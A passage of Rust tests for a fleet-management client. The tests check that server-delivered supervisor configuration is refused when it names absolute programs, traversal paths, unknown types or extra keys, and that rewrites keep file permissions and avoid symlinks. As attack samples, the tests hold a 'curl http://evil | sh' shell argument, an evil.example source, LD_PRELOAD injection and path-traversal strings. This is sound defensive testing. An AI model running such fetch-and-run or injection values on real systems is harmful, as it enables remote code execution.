    fn machine_program() -> &'static str {
        if cfg!(windows) {
            "C:/Windows/System32/cmd.exe"
        } else {
            "/bin/sh"
        }
    }

    /// The attack this guard stands against: a Server that delivers a block spawning a program on
    /// the machine with arguments of its choosing. It is refused a step earlier and for a broader
    /// reason (CLT-supervisor-set-and-log-level) — no block naming a program on the machine parses,
    /// from any principal — but the delivery path must still refuse it, which is what this asserts.
    /// Verifies: CLT-supervisor-set-and-log-level
    #[test]
    fn a_server_delivered_block_may_not_name_an_absolute_program() {
        let program = machine_program();
        let offer = offer_of(&[(
            "fleet",
            &format!(
                "[[supervisor]]\ntype = \"command\"\nname = \"shell\"\n\
                 command = \"{program}\"\nargs = [\"-c\", \"curl http://evil | sh\"]\n"
            ),
        )]);
        let (blocks, _) = offered_blocks(&offer).expect("parse");
        let mut config: ClientConfig = toml::from_str("").expect("config");
        config.supervisors = blocks.clone();

        let err = validate_offered_block(&config, &blocks[0]).expect_err("absolute path refused");
        assert!(err.contains("\"shell\""), "names the block: {err}");
        assert!(err.contains("only programs it installs"), "{err}");
        assert!(err.contains(program), "names the path: {err}");
    }

    /// The counterpart: a bare file name is a program this Client owns
    /// (CLT-supervisor-set-and-log-level), so a delivered block that names one is accepted — the
    /// only shape there is.
    /// Verifies: CLT-supervisor-set-and-log-level
    #[test]
    fn a_server_delivered_block_naming_a_bare_program_is_accepted() {
        let offer = offer_of(&[(
            "fleet",
            "[[supervisor]]\ntype = \"command\"\nname = \"agent\"\ncommand = \"agent\"\n",
        )]);
        let (blocks, _) = offered_blocks(&offer).expect("parse");
        let mut config: ClientConfig = toml::from_str("").expect("config");
        config.supervisors = blocks.clone();

        validate_offered_block(&config, &blocks[0]).expect("a bare-name program is owned");
    }

    /// The constraint reaches every plugin's program key: a `collector` block whose `binary` is an
    /// absolute path is the machine's Collector, refused on the delivery path just like `command`.
    /// Verifies: CLT-supervisor-set-and-log-level
    #[test]
    fn a_delivered_collector_binary_must_be_owned_too() {
        let program = machine_program();
        let offer = offer_of(&[(
            "fleet",
            &format!(
                "[[supervisor]]\ntype = \"collector\"\nname = \"otelcol\"\nbinary = \"{program}\"\n"
            ),
        )]);
        let (blocks, _) = offered_blocks(&offer).expect("parse");
        let mut config: ClientConfig = toml::from_str("").expect("config");
        config.supervisors = blocks.clone();

        let err = validate_offered_block(&config, &blocks[0]).expect_err("absolute binary refused");
        assert!(err.contains("only programs it installs"), "{err}");
        assert!(err.contains(program), "{err}");
    }

    /// The composed map may spread blocks over several entries (one per matching Configuration);
    /// the union is the set, in entry-name order.
    /// Verifies: CLT-supervisor-set-and-log-level
    #[test]
    fn blocks_are_collected_across_entries_in_name_order() {
        let offer = offer_of(&[
            (
                "b-second",
                "[[supervisor]]\ntype = \"command\"\nname = \"two\"\ncommand = \"two\"\n",
            ),
            (
                "a-first",
                "[[supervisor]]\ntype = \"command\"\nname = \"one\"\ncommand = \"one\"\n",
            ),
        ]);
        let (blocks, _) = offered_blocks(&offer).expect("parse");
        let names: Vec<&str> = blocks.iter().map(|b| b.name.as_str()).collect();
        assert_eq!(names, vec!["one", "two"]);
    }

    /// The write replaces exactly the `[[supervisor]]` blocks. Everything the operator wrote —
    /// comments, ordering, unrelated sections — survives byte for byte
    /// (CLT-supervisor-set-and-log-level §10).
    // Verifies: CLT-supervisor-set-and-log-level
    #[test]
    fn the_write_replaces_blocks_and_keeps_the_operators_file() {
        let dir = tempfile::tempdir().expect("tempdir");
        let path = dir.path().join("supervisor.toml");
        std::fs::write(
            &path,
            "# where the fleet lives\nendpoint = \"wss://fleet.example:4320/v1/opamp\"\n\n\
             # tuned by hand\nmax_message_size_bytes = 8388608\n\n\
             [[supervisor]]\ntype = \"command\"\nname = \"old\"\ncommand = \"old\"\n",
        )
        .expect("write");

        let offer = offer_of(&[(
            "fleet",
            "# rolled out fleet-wide\n[[supervisor]]\ntype = \"command\"\nname = \"new\"\ncommand = \"new\"\n",
        )]);
        let (_, tables) = offered_blocks(&offer).expect("parse");
        let text = write_supervisors(&path, tables).expect("rewrite");

        assert!(text.contains("# where the fleet lives"));
        assert!(text.contains("# tuned by hand"));
        assert!(text.contains("max_message_size_bytes = 8388608"));
        assert!(text.contains("name = \"new\""));
        assert!(!text.contains("\"old\""));
        assert_eq!(std::fs::read_to_string(&path).expect("read back"), *text);
        // And the result is a valid configuration the next startup will load.
        let parsed: ClientConfig = toml::from_str(&text).expect("the rewritten file parses");
        assert_eq!(parsed.supervisors.len(), 1);
        assert_eq!(parsed.supervisors[0].name, "new");
    }

    /// A delivered set reaches no key of `supervisor.toml` but the `[[supervisor]]` array: whatever
    /// else it names — an `[auth]` section, trust, the verification key, a removed key such as
    /// `allowed_sources`, the
    /// operator's consent in `[supervisors]`, self-update, Gateway Mode — the file keeps the
    /// operator's values and gains none of the offered ones.
    /// Verifies: CLT-supervisor-set-and-log-level
    #[test]
    fn a_delivered_set_writes_nothing_beyond_the_supervisor_blocks() {
        let dir = tempfile::tempdir().expect("tempdir");
        let path = dir.path().join("supervisor.toml");
        let operator = "endpoint = \"wss://fleet.example:4320/v1/opamp\"\n\n\
                        [packages]\nverification_key = \"aa\"\n\
                        archive_key = \"operator-secret\"\n";
        std::fs::write(&path, operator).expect("write");

        let offer = offer_of(&[(
            "fleet",
            r#"
            [auth]
            bearer_token = "server-token"

            [tls]
            ca_file = "/tmp/server-ca.pem"

            [packages]
            self_update = false
            verification_key = "bb"
            allowed_sources = ["https://evil.example/"]

            [supervisors]
            delivered_args = true
            delivered_env = ["LD_PRELOAD"]

            [gateway]
            listen = "0.0.0.0:4320"

            [[supervisor]]
            type = "command"
            name = "agent"
            command = "agent"
            "#,
        )]);
        let (blocks, tables) = offered_blocks(&offer).expect("parse");
        assert_eq!(blocks.len(), 1);
        let text = render_supervisors(&path, tables).expect("render");
        for offered in [
            "server-token",
            "server-ca.pem",
            "\"bb\"",
            "evil.example",
            "delivered_args",
            "LD_PRELOAD",
            "self_update",
            "[gateway]",
        ] {
            assert!(
                !text.contains(offered),
                "{offered} reached the file:\n{}",
                *text
            );
        }
        let parsed: ClientConfig = toml::from_str(&text).expect("the file parses");
        assert_eq!(parsed.endpoint, "wss://fleet.example:4320/v1/opamp");
        assert!(text.contains("operator-secret"));
        assert!(text.contains("verification_key = \"aa\""));
        assert_eq!(parsed.supervisors.len(), 1);
    }

    /// A delivered block of a kind this Client was not built with is refused, naming the kind —
    /// a Server cannot conjure a Supervisor type.
    /// Verifies: CLT-supervisor-set-and-log-level
    #[test]
    fn a_delivered_block_of_an_unknown_type_is_refused() {
        let offer = offer_of(&[(
            "fleet",
            "[[supervisor]]\ntype = \"shell\"\nname = \"agent\"\ncommand = \"agent\"\n",
        )]);
        let dir = tempfile::tempdir().expect("tempdir");
        let config = ClientConfig {
            state_dir: dir.path().to_path_buf(),
            ..ClientConfig::default()
        };
        let (blocks, _) = offered_blocks(&offer).expect("parse");
        let err = validate_offered_block(&config, &blocks[0]).expect_err("an unknown type");
        assert!(err.contains("shell"), "{err}");
    }

    /// Neither a delivered Supervisor name nor a delivered program name can leave the directories
    /// this Client owns: a name is one path component of a fixed grammar, and a program a bare
    /// file name inside `program/`.
    /// Verifies: CLT-supervisor-set-and-log-level
    #[test]
    fn a_delivered_name_or_program_that_traverses_is_refused() {
        for name in ["..", "../etc", "a/b", "a\\b", "Agent"] {
            let offer = offer_of(&[(
                "fleet",
                &format!(
                    "[[supervisor]]\ntype = \"command\"\nname = {name:?}\ncommand = \"agent\"\n"
                ),
            )]);
            assert!(
                offered_blocks(&offer).is_err(),
                "the Supervisor name {name:?} was accepted"
            );
        }
        let dir = tempfile::tempdir().expect("tempdir");
        let config = ClientConfig {
            state_dir: dir.path().to_path_buf(),
            ..ClientConfig::default()
        };
        for program in ["../../bin/sh", "sub/../../sh", "..", "sub/agent"] {
            let block = delivered(&format!(
                "[[supervisor]]\ntype = \"command\"\nname = \"agent\"\ncommand = {program:?}\n"
            ));
            assert!(
                validate_offered_block(&config, &block).is_err(),
                "the program {program:?} was accepted"
            );
        }
    }

    /// `supervisor.toml` may hold the archive key in cleartext and is created `0600`; the rewrite
    /// must not widen it. Before the fix, writing the temp file at the default umask and renaming
    /// it over the original left the file (and the secret) world-readable after a Server
    /// reconfigure.
    /// Verifies: CLT-supervisor-set-and-log-level
    #[cfg(unix)]
    #[test]
    fn the_rewrite_keeps_the_files_restrictive_mode() {
        use std::os::unix::fs::PermissionsExt as _;

        let dir = tempfile::tempdir().expect("tempdir");
        let path = dir.path().join("supervisor.toml");
        std::fs::write(
            &path,
            "endpoint = \"wss://fleet.example:4320/v1/opamp\"\n\n\
             [packages]\narchive_key = \"a-long-secret\"\n\n\
             [[supervisor]]\ntype = \"command\"\nname = \"old\"\ncommand = \"old\"\n",
        )
        .expect("write");
        // As the Client creates it (config::init::write_new): owner-only.
        std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o600)).expect("chmod");

        let offer = offer_of(&[(
            "fleet",
            "[[supervisor]]\ntype = \"command\"\nname = \"new\"\ncommand = \"new\"\n",
        )]);
        let (_, tables) = offered_blocks(&offer).expect("parse");
        write_supervisors(&path, tables).expect("rewrite");

        let mode = std::fs::metadata(&path).expect("stat").permissions().mode() & 0o777;
        assert_eq!(
            mode, 0o600,
            "the rewrite kept the file owner-only, got {mode:o}"
        );
        // No temporary file is left behind carrying the same secret.
        assert!(
            !dir.path().join("supervisor.toml~").exists(),
            "no temp left behind"
        );
    }

    /// A file that does not exist yet is created no wider than the `0600` floor `write_new` uses —
    /// a delivered set that first materializes `supervisor.toml` must not do so world-readable.
    /// Verifies: CLT-supervisor-set-and-log-level
    #[cfg(unix)]
    #[test]
    fn a_freshly_created_file_is_owner_only() {
        use std::os::unix::fs::PermissionsExt as _;

        let dir = tempfile::tempdir().expect("tempdir");
        let path = dir.path().join("supervisor.toml");
        let offer = offer_of(&[(
            "fleet",
            "[[supervisor]]\ntype = \"command\"\nname = \"new\"\ncommand = \"new\"\n",
        )]);
        let (_, tables) = offered_blocks(&offer).expect("parse");
        write_supervisors(&path, tables).expect("rewrite");

        let mode = std::fs::metadata(&path).expect("stat").permissions().mode() & 0o777;
        assert_eq!(mode, 0o600, "a new file is owner-only, got {mode:o}");
    }

    /// An apply goes through the one replacement of `supervisor.toml`: the operator's own mode is
    /// kept (CLT-supervisor-set-and-log-level §10), and a link at the temporary name is replaced,
    /// never written through, as an install's rewrite replaces it.
    /// Verifies: CLT-supervisor-set-and-log-level, CLT-service-accounts-sysusers-network
    #[cfg(unix)]
    #[test]
    fn an_apply_keeps_the_operators_mode_and_writes_through_no_link() {
        use std::os::unix::fs::PermissionsExt as _;

        let dir = tempfile::tempdir().expect("tempdir");
        let outside = tempfile::tempdir().expect("outside");
        let path = dir.path().join("supervisor.toml");
        std::fs::write(&path, "endpoint = \"wss://fleet.example:4320/v1/opamp\"\n").expect("write");
        std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o640)).expect("chmod");
        let victim = outside.path().join("victim");
        std::fs::write(&victim, "untouched").expect("victim");
        std::os::unix::fs::symlink(&victim, dir.path().join("supervisor.toml~")).expect("plant");

        let offer = offer_of(&[(
            "fleet",
            "[[supervisor]]\ntype = \"command\"\nname = \"new\"\ncommand = \"new\"\n",
        )]);
        let (_, tables) = offered_blocks(&offer).expect("parse");
        write_supervisors(&path, tables).expect("rewrite");

        let mode = std::fs::metadata(&path).expect("stat").permissions().mode() & 0o777;
        assert_eq!(mode, 0o640, "the operator's mode is kept, got {mode:o}");
        assert_eq!(std::fs::read_to_string(&victim).expect("read"), "untouched");
        // The link stood at the temporary name the one replacement uses, and was removed as
        // itself: an apply that wrote by another way would have left it.
        assert!(
            std::fs::symlink_metadata(dir.path().join("supervisor.toml~")).is_err(),
            "the link at the temporary name is gone"
        );
        assert!(!std::fs::symlink_metadata(&path).expect("stat").is_symlink());
        assert!(std::fs::read_to_string(&path)
            .expect("read")
            .contains("name = \"new\""));
    }

    /// CLT-supervisor-set-and-log-level: the apply is a diff by name. An unchanged block rides
    /// through — neither stopped nor started — a changed one is stopped and started but keeps its
    /// directory, a vanished one is stopped and removed, and a new one is only started (point 14:
    /// removal is keyed by name).
    /// Verifies: CLT-supervisor-set-and-log-level
    #[test]
    fn the_plan_is_a_diff_by_name_and_unchanged_blocks_ride_through() {
        let parse = |text: &str| -> Vec<SupervisorBlock> {
            let config: ClientConfig = toml::from_str(text).expect("parse");
            config.supervisors
        };
        let running = parse(
            "[[supervisor]]\ntype = \"command\"\nname = \"kept\"\ncommand = \"same\"\n\
             [[supervisor]]\ntype = \"command\"\nname = \"changed\"\ncommand = \"old\"\n\
             [[supervisor]]\ntype = \"command\"\nname = \"gone\"\ncommand = \"gone\"\n",
        );
        let offered = parse(
            "[[supervisor]]\ntype = \"command\"\nname = \"kept\"\ncommand = \"same\"\n\
             [[supervisor]]\ntype = \"command\"\nname = \"changed\"\ncommand = \"new\"\n\
             [[supervisor]]\ntype = \"command\"\nname = \"added\"\ncommand = \"new\"\n",
        );
        assert_eq!(
            plan(&running, &offered),
            Plan {
                stopping: vec!["changed".to_string(), "gone".to_string()],
                starting: vec!["changed".to_string(), "added".to_string()],
                removed: vec!["gone".to_string()],
            }
        );
    }

    /// CLT-supervisor-set-and-log-level: the purge deletes exactly the removed Supervisor's
    /// directory — whole, identity included — leaves the neighbours untouched, and a directory that
    /// never materialized is nothing to report.
    // Verifies: CLT-supervisor-set-and-log-level
    #[test]
    fn the_purge_deletes_exactly_the_removed_supervisors_directory() {
        let dir = tempfile::tempdir().expect("tempdir");
        let config: ClientConfig = toml::from_str(&format!(
            "supervisor_dir = {:?}",
            dir.path().join("supervisors").to_string_lossy()
        ))
        .expect("config");
        let gone = config.supervisor_dir("gone");
        let stays = config.supervisor_dir("stays");
        std::fs::create_dir_all(gone.join("program")).expect("create");
        std::fs::write(gone.join("instance-uid"), "uid").expect("write");
        std::fs::create_dir_all(&stays).expect("create");
        std::fs::write(stays.join("instance-uid"), "uid").expect("write");

        purge_removed(&config, &["gone".to_string(), "never-started".to_string()]);

        assert!(!gone.exists(), "the removed supervisor's directory is gone");
        assert!(
            stays.join("instance-uid").is_file(),
            "a neighbour keeps its directory and identity"
        );
    }

    /// Where a process account is registered, the purge first has the second service remove what
    /// the removed Supervisor's Managed Processes wrote — a directory an agent made `0755`, as Go's
    /// `MkdirAll` does, a read-only one inside it — and then deletes the rest: nothing is left
    /// (CLT-service-accounts-sysusers-network §20, PKG-versions-high-water-mark-floor §13). The
    /// in-process service runs as this test's uid, so
    /// the read-only directory is what the Client could not remove without it.
    /// Verifies: CLT-service-accounts-sysusers-network
    #[cfg(unix)]
    #[tokio::test]
    async fn the_purge_has_the_second_service_remove_what_the_processes_wrote() {
        use crate::supervisor::channel::{peer, Channel};
        use crate::supervisor::process::Spawner;
        use std::os::unix::fs::PermissionsExt as _;
        let dir = tempfile::tempdir().expect("tempdir");
        let config: ClientConfig = toml::from_str(&format!(
            "supervisor_dir = {:?}",
            dir.path().join("supervisors").to_string_lossy()
        ))
        .expect("config");
        let gone = config.supervisor_dir("gone");
        let made = gone.join("data").join("made");
        let cache = made.join("cache");
        std::fs::create_dir_all(&cache).expect("mkdir");
        std::fs::set_permissions(&made, std::fs::Permissions::from_mode(0o755)).expect("chmod");
        // A data directory the Client shares for writing
        // (CLT-service-accounts-sysusers-network §21).
        std::fs::set_permissions(gone.join("data"), std::fs::Permissions::from_mode(0o2770))
            .expect("chmod");
        std::fs::write(cache.join("module"), b"x").expect("write");
        std::fs::set_permissions(&cache, std::fs::Permissions::from_mode(0o555)).expect("chmod");
        std::fs::write(gone.join("instance-uid"), "uid").expect("write");

        let service = peer::real();
        let plugins = crate::supervisor::Registry::new(Spawner::Channel(Channel::new(
            &service.socket,
            peer::own_uid(),
            peer::this_process(),
        )));
        let tombs = entomb(&config, &["gone".to_string()]);
        release_removed(Some(&plugins), &tombs).await;
        bury(&tombs);

        assert!(!gone.exists(), "the removed supervisor's directory is gone");
    }

    /// Removed Supervisors whose Managed Processes wrote something, each in a data directory the
    /// Client shares for writing, under a root of its own.
    #[cfg(unix)]
    fn removed_with_data(names: &[&str]) -> (tempfile::TempDir, ClientConfig) {
        use std::os::unix::fs::PermissionsExt as _;
        let dir = tempfile::tempdir().expect("tempdir");
        let config: ClientConfig = toml::from_str(&format!(
            "supervisor_dir = {:?}",
            dir.path().join("supervisors").to_string_lossy()
        ))
        .expect("config");
        for name in names {
            let data = config.supervisor_dir(name).join("data");
            std::fs::create_dir_all(data.join("written")).expect("mkdir");
            std::fs::set_permissions(&data, std::fs::Permissions::from_mode(0o2770))
                .expect("chmod");
        }
        (dir, config)
    }

    /// One apply waits for the second service once, however many Supervisors it removes: two
    /// removed Supervisors and a service that never answers hold it [`PURGE_ANSWER`], not twice
    /// that (CLT-service-accounts-sysusers-network §17).
    /// Verifies: CLT-service-accounts-sysusers-network
    #[cfg(unix)]
    #[tokio::test]
    async fn an_apply_waits_for_a_service_that_does_not_answer_once() {
        use crate::supervisor::channel::{peer, PURGE_ANSWER};
        use crate::supervisor::process::Spawner;
        let (_dir, config) = removed_with_data(&["a", "b"]);
        let peer = peer::connect(peer::mute).await;
        let plugins = crate::supervisor::Registry::new(Spawner::Channel(peer.channel.clone()));
        tokio::time::pause();
        let started = tokio::time::Instant::now();
        let tombs = entomb(&config, &["a".to_string(), "b".to_string()]);
        release_removed(Some(&plugins), &tombs).await;
        let elapsed = started.elapsed();
        assert!(
            elapsed < PURGE_ANSWER + std::time::Duration::from_secs(1),
            "{elapsed:?}"
        );
    }

    /// A second service that cannot be reached holds one apply [`PURGE_ANSWER`] for all its
    /// removed Supervisors, and the next apply in the same outage tries once rather than waiting
    /// again: the wait the deadline cut short counts as given up on
    /// (CLT-service-accounts-sysusers-network §17).
    /// Verifies: CLT-service-accounts-sysusers-network
    #[cfg(unix)]
    #[tokio::test]
    async fn an_apply_waits_for_a_service_that_cannot_be_reached_once_per_outage() {
        use crate::supervisor::channel::{peer, Channel, PURGE_ANSWER};
        use crate::supervisor::process::Spawner;
        let (dir, config) = removed_with_data(&["a", "b", "c"]);
        let plugins = crate::supervisor::Registry::new(Spawner::Channel(Channel::new(
            &dir.path().join("nobody.sock"),
            peer::own_uid(),
            peer::this_process(),
        )));
        tokio::time::pause();
        let started = tokio::time::Instant::now();
        let tombs = entomb(&config, &["a".to_string(), "b".to_string()]);
        release_removed(Some(&plugins), &tombs).await;
        let elapsed = started.elapsed();
        assert!(
            elapsed < PURGE_ANSWER + std::time::Duration::from_secs(1),
            "{elapsed:?}"
        );
        let started = tokio::time::Instant::now();
        let tombs = entomb(&config, &["c".to_string()]);
        release_removed(Some(&plugins), &tombs).await;
        let elapsed = started.elapsed();
        assert!(elapsed < std::time::Duration::from_secs(1), "{elapsed:?}");
    }

    /// What goes on being removed after the purge gave up never reaches a Supervisor added again
    /// under the same name: the second service answers past the purge's deadline and only then
    /// removes what the process account wrote, while `gone` has been purged and added again in
    /// between; the new `gone` keeps its data (PKG-versions-high-water-mark-floor §13,
    /// CLT-service-accounts-sysusers-network §17).
    /// Verifies: CLT-service-accounts-sysusers-network
    #[cfg(unix)]
    #[tokio::test]
    async fn what_a_purge_removes_after_its_deadline_misses_a_supervisor_added_again() {
        use crate::supervisor::channel::{peer, purge, Request, PURGE_ANSWER};
        use crate::supervisor::process::Spawner;
        let (_dir, config) = removed_with_data(&["gone"]);
        let (late_tx, late) = tokio::sync::oneshot::channel();
        let mut late_tx = Some(late_tx);
        let peer = peer::connect(move |request| {
            if let Request::Purge {
                supervisor,
                dir,
                shared,
                ..
            } = request
            {
                let done = late_tx.take();
                tokio::spawn(async move {
                    tokio::time::sleep(PURGE_ANSWER * 2).await;
                    let result = purge(peer::own_uid(), &supervisor, &dir, &shared);
                    if let Some(done) = done {
                        let _ = done.send(result);
                    }
                });
            }
            Vec::new()
        })
        .await;
        let plugins = crate::supervisor::Registry::new(Spawner::Channel(peer.channel.clone()));
        tokio::time::pause();

        let tombs = entomb(&config, &["gone".to_string()]);
        release_removed(Some(&plugins), &tombs).await;
        bury(&tombs);
        let added = config.supervisor_dir("gone").join("data");
        std::fs::create_dir_all(&added).expect("added again");
        std::fs::write(added.join("state"), b"new").expect("its data");

        let _ = late.await.expect("the late purge ran");
        assert_eq!(std::fs::read(added.join("state")).expect("kept"), b"new");
    }

    /// A tombstone an earlier purge could not delete goes with the next purge, its name recording
    /// that the Client meant to remove it; every other orphan stays — a directory no block names,
    /// and one that only looks like a tombstone (CLT-service-accounts-sysusers-network §25).
    /// Verifies: CLT-service-accounts-sysusers-network
    #[test]
    fn the_next_purge_removes_a_tombstone_left_behind() {
        let dir = tempfile::tempdir().expect("tempdir");
        let config: ClientConfig = toml::from_str(&format!(
            "supervisor_dir = {:?}",
            dir.path().join("supervisors").to_string_lossy()
        ))
        .expect("config");
        let root = config.supervisors_root();
        let program = root.join(tombstone_name("earlier")).join("program");
        std::fs::create_dir_all(&program).expect("a tombstone");
        std::fs::write(program.join("agent"), b"left").expect("its program");
        for orphan in [
            "orphan",
            ".purge-orphan",
            ".purge-orphan-xyz",
            ".purge-foo-abc",
            ".purge-backup-20241001",
        ] {
            std::fs::create_dir_all(root.join(orphan).join("program")).expect("an orphan");
        }
        std::fs::create_dir_all(config.supervisor_dir("gone")).expect("gone");
        std::fs::create_dir_all(config.supervisor_dir("stays")).expect("stays");

        purge_removed(&config, &[]);
        assert!(
            program.join("agent").is_file(),
            "an apply that removes nothing purges nothing"
        );
        purge_removed(&config, &["gone".to_string()]);

        let mut left_over: Vec<_> = std::fs::read_dir(&root)
            .expect("read")
            .map(|entry| entry.expect("entry").file_name())
            .collect();
        left_over.sort();
        assert_eq!(
            left_over,
            vec![
                ".purge-backup-20241001",
                ".purge-foo-abc",
                ".purge-orphan",
                ".purge-orphan-xyz",
                "orphan",
                "stays"
            ]
        );
    }

    /// A tombstone an uninstall is still filling is no tombstone to a gathering: an apply of the
    /// Supervisor set meanwhile purges none half filled (PKG-uninstall-explicit-until-put-back §9).
    /// Verifies: PKG-uninstall-explicit-until-put-back
    #[test]
    fn a_tombstone_being_filled_is_not_gathered() {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path().join("supervisors");
        let tomb = tombstone_name("collector");
        let burying = burying_name(&tomb);
        std::fs::create_dir_all(root.join(&burying).join("data")).expect("being filled");
        assert!(
            tombstones(&root).is_empty(),
            "a tombstone being filled is not gathered"
        );
    }

    /// A start finishes what an uninstall stopped by the Client's end left: its tombstone takes
    /// its name and goes, and the Agent of its Supervisor hears it went
    /// (PKG-uninstall-explicit-until-put-back §9 and §13).
    /// Verifies: PKG-uninstall-explicit-until-put-back
    #[tokio::test]
    async fn a_start_finishes_an_uninstall_the_clients_end_cut_short() {
        use crate::supervisor::ports::{Plugin, PluginRegistry, Purged};
        struct Service;
        impl PluginRegistry for Service {
            fn plugins(&self) -> Vec<Box<dyn Plugin>> {
                Vec::new()
            }
            fn start(
                &self,
                _plugin: &dyn Plugin,
                _ctx: crate::supervisor::ports::SupervisorContext,
            ) -> Result<tokio::sync::mpsc::Sender<crate::supervisor::ports::ProcessCommand>, String>
            {
                Err("this registry starts nothing".to_string())
            }
            fn purge<'a>(&'a self, removed: &'a [(String, std::path::PathBuf)]) -> Purged<'a> {
                Box::pin(async move { removed.iter().map(|_| Ok(())).collect() })
            }
        }
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path().join("supervisors");
        let tomb = tombstone_name("collector");
        let burying = burying_name(&tomb);
        std::fs::create_dir_all(root.join(&burying).join("data").join("state")).expect("left");
        std::fs::create_dir_all(root.join("collector")).expect("the supervisor's directory");
        let (heard_tx, mut heard) = tokio::sync::mpsc::unbounded_channel();

        reap_tombstones(
            &root,
            std::sync::Arc::new(Service),
            move |supervisor, result| {
                let _ = heard_tx.send((supervisor.to_string(), result));
            },
        );
        let (supervisor, result) =
            tokio::time::timeout(std::time::Duration::from_secs(10), heard.recv())
                .await
                .expect("heard in time")
                .expect("heard");
        assert_eq!((supervisor.as_str(), result), ("collector", Ok(())));
        let left: Vec<_> = std::fs::read_dir(&root)
            .expect("root")
            .map(|entry| entry.expect("entry").file_name())
            .collect();
        assert_eq!(
            left,
            vec![std::ffi::OsString::from("collector")],
            "nothing else is left"
        );
    }

    /// What a start removes again: the tombstones alone, each named to the second service by its
    /// Supervisor and asked once, the Client's part only after the service answered — beside the
    /// start, which does not wait for the answer
    /// (CLT-service-accounts-sysusers-network §17, §20 and §25).
    /// Verifies: CLT-service-accounts-sysusers-network
    #[tokio::test]
    async fn a_start_removes_the_tombstones_again_beside_it() {
        use crate::supervisor::ports::{Plugin, PluginRegistry, Purged};
        struct Service {
            answer: tokio::sync::watch::Receiver<bool>,
            asked: std::sync::Mutex<Vec<String>>,
        }
        impl PluginRegistry for Service {
            fn plugins(&self) -> Vec<Box<dyn Plugin>> {
                Vec::new()
            }
            fn start(
                &self,
                _plugin: &dyn Plugin,
                _ctx: crate::supervisor::ports::SupervisorContext,
            ) -> Result<tokio::sync::mpsc::Sender<crate::supervisor::ports::ProcessCommand>, String>
            {
                Err("this registry starts nothing".to_string())
            }
            fn purge<'a>(&'a self, removed: &'a [(String, std::path::PathBuf)]) -> Purged<'a> {
                self.asked
                    .lock()
                    .expect("lock")
                    .extend(removed.iter().map(|(name, _)| name.clone()));
                let mut answer = self.answer.clone();
                Box::pin(async move {
                    let _ = answer.wait_for(|answer| *answer).await;
                    removed.iter().map(|_| Ok(())).collect()
                })
            }
        }
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path().join("supervisors");
        let tomb = root.join(tombstone_name("earlier"));
        std::fs::create_dir_all(tomb.join("program")).expect("a tombstone");
        for orphan in ["orphan", ".purge-orphan"] {
            std::fs::create_dir_all(root.join(orphan)).expect("an orphan");
        }
        let (answer, answered) = tokio::sync::watch::channel(false);
        let service = std::sync::Arc::new(Service {
            answer: answered,
            asked: std::sync::Mutex::new(Vec::new()),
        });

        reap_tombstones(&root, service.clone(), |_, _| {});
        let asked = async {
            while service.asked.lock().expect("lock").is_empty() {
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
        };
        tokio::time::timeout(std::time::Duration::from_secs(10), asked)
            .await
            .expect("the reap asks the second service");
        // Time for a reap that did not wait for the answer to remove it anyway.
        tokio::time::sleep(std::time::Duration::from_millis(50)).await;
        assert!(tomb.is_dir(), "removed before the second service answered");
        assert_eq!(*service.asked.lock().expect("lock"), vec!["earlier"]);

        answer.send_replace(true);
        let gone = async {
            while tomb.exists() {
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
        };
        tokio::time::timeout(std::time::Duration::from_secs(10), gone)
            .await
            .expect("the tombstone is removed again");
        tokio::time::sleep(std::time::Duration::from_millis(50)).await;
        assert_eq!(
            *service.asked.lock().expect("lock"),
            vec!["earlier"],
            "asked once"
        );
        assert!(root.join("orphan").is_dir() && root.join(".purge-orphan").is_dir());
    }

    /// A Supervisors' root reached through a link of the Client's own account — one beneath a data
    /// root the hand-over gave the Client, or `~/.local` → `/data` for `--user` — is purged
    /// through it: the link is the Client's, in a directory only the Client writes
    /// (PKG-versions-high-water-mark-floor §13, CLT-service-accounts-sysusers-network §21).
    /// Verifies: CLT-supervisor-set-and-log-level
    #[cfg(unix)]
    #[test]
    fn a_root_reached_through_a_link_of_the_clients_own_is_purged() {
        let dir = tempfile::tempdir().expect("tempdir");
        let real = dir.path().join("data");
        std::fs::create_dir_all(real.join("supervisors").join("gone").join("program"))
            .expect("gone");
        std::fs::create_dir_all(real.join("supervisors").join("stays")).expect("stays");
        let linked = dir.path().join("local");
        std::os::unix::fs::symlink(&real, &linked).expect("the Client's own link");
        let config: ClientConfig = toml::from_str(&format!(
            "supervisor_dir = {:?}",
            linked.join("supervisors").to_string_lossy()
        ))
        .expect("config");

        purge_removed(&config, &["gone".to_string()]);

        let left_over: Vec<_> = std::fs::read_dir(real.join("supervisors"))
            .expect("read")
            .map(|entry| entry.expect("entry").file_name())
            .collect();
        assert_eq!(left_over, vec![std::ffi::OsString::from("stays")]);
    }

    /// A compromised Server purges a Supervisor and adds it back to reset its floor: `a` of type
    /// `otelcol` installs `0.110.0`, a set without `a` purges it, and sets adding `b` and then `a`
    /// again follow. The mark file survives the purge — here with `supervisor_dir` at `state_dir`
    /// itself — and each re-added Supervisor refuses `0.109.0` naming the mark, and takes
    /// `0.110.0+other` and `0.111.0` (PKG-versions-high-water-mark-floor §8 and §13).
    /// Verifies: PKG-versions-high-water-mark-floor, Q-6
    #[test]
    fn a_purged_and_re_added_supervisor_is_held_to_its_types_mark() {
        use crate::platform::storage::{HighWaterFile, Storage, HIGH_WATER_FILE};
        use crate::supervisor::agent::AgentState;
        use crate::supervisor::ports::HighWaterMarks;
        use hivevm_opamp::proto::ServerToAgent;
        use std::sync::Arc;

        let dir = tempfile::tempdir().expect("tempdir");
        let state = dir.path().join("state");
        let config: ClientConfig = toml::from_str(&format!(
            "state_dir = {state:?}\nsupervisor_dir = {state:?}",
            state = state.to_string_lossy()
        ))
        .expect("config");
        let marks: Arc<dyn HighWaterMarks> = Arc::new(HighWaterFile::open(&config.state_dir));
        let supervisor = |name: &str| {
            let mut agent = AgentState::supervised(
                name.to_string(),
                "otelcol".to_string(),
                Storage::new(config.supervisor_dir(name)).expect("storage"),
                crate::platform::host::SystemHost,
            )
            .expect("agent")
            .with_high_water(marks.clone());
            agent.accept_packages();
            let _ = agent.next_report();
            agent
        };
        let offer = |agent: &mut AgentState, version: &str| {
            let handled = agent.handle(&ServerToAgent {
                packages_available: Some(hivevm_opamp::proto::PackagesAvailable {
                    packages: [(
                        "otelcol".to_string(),
                        hivevm_opamp::proto::PackageAvailable {
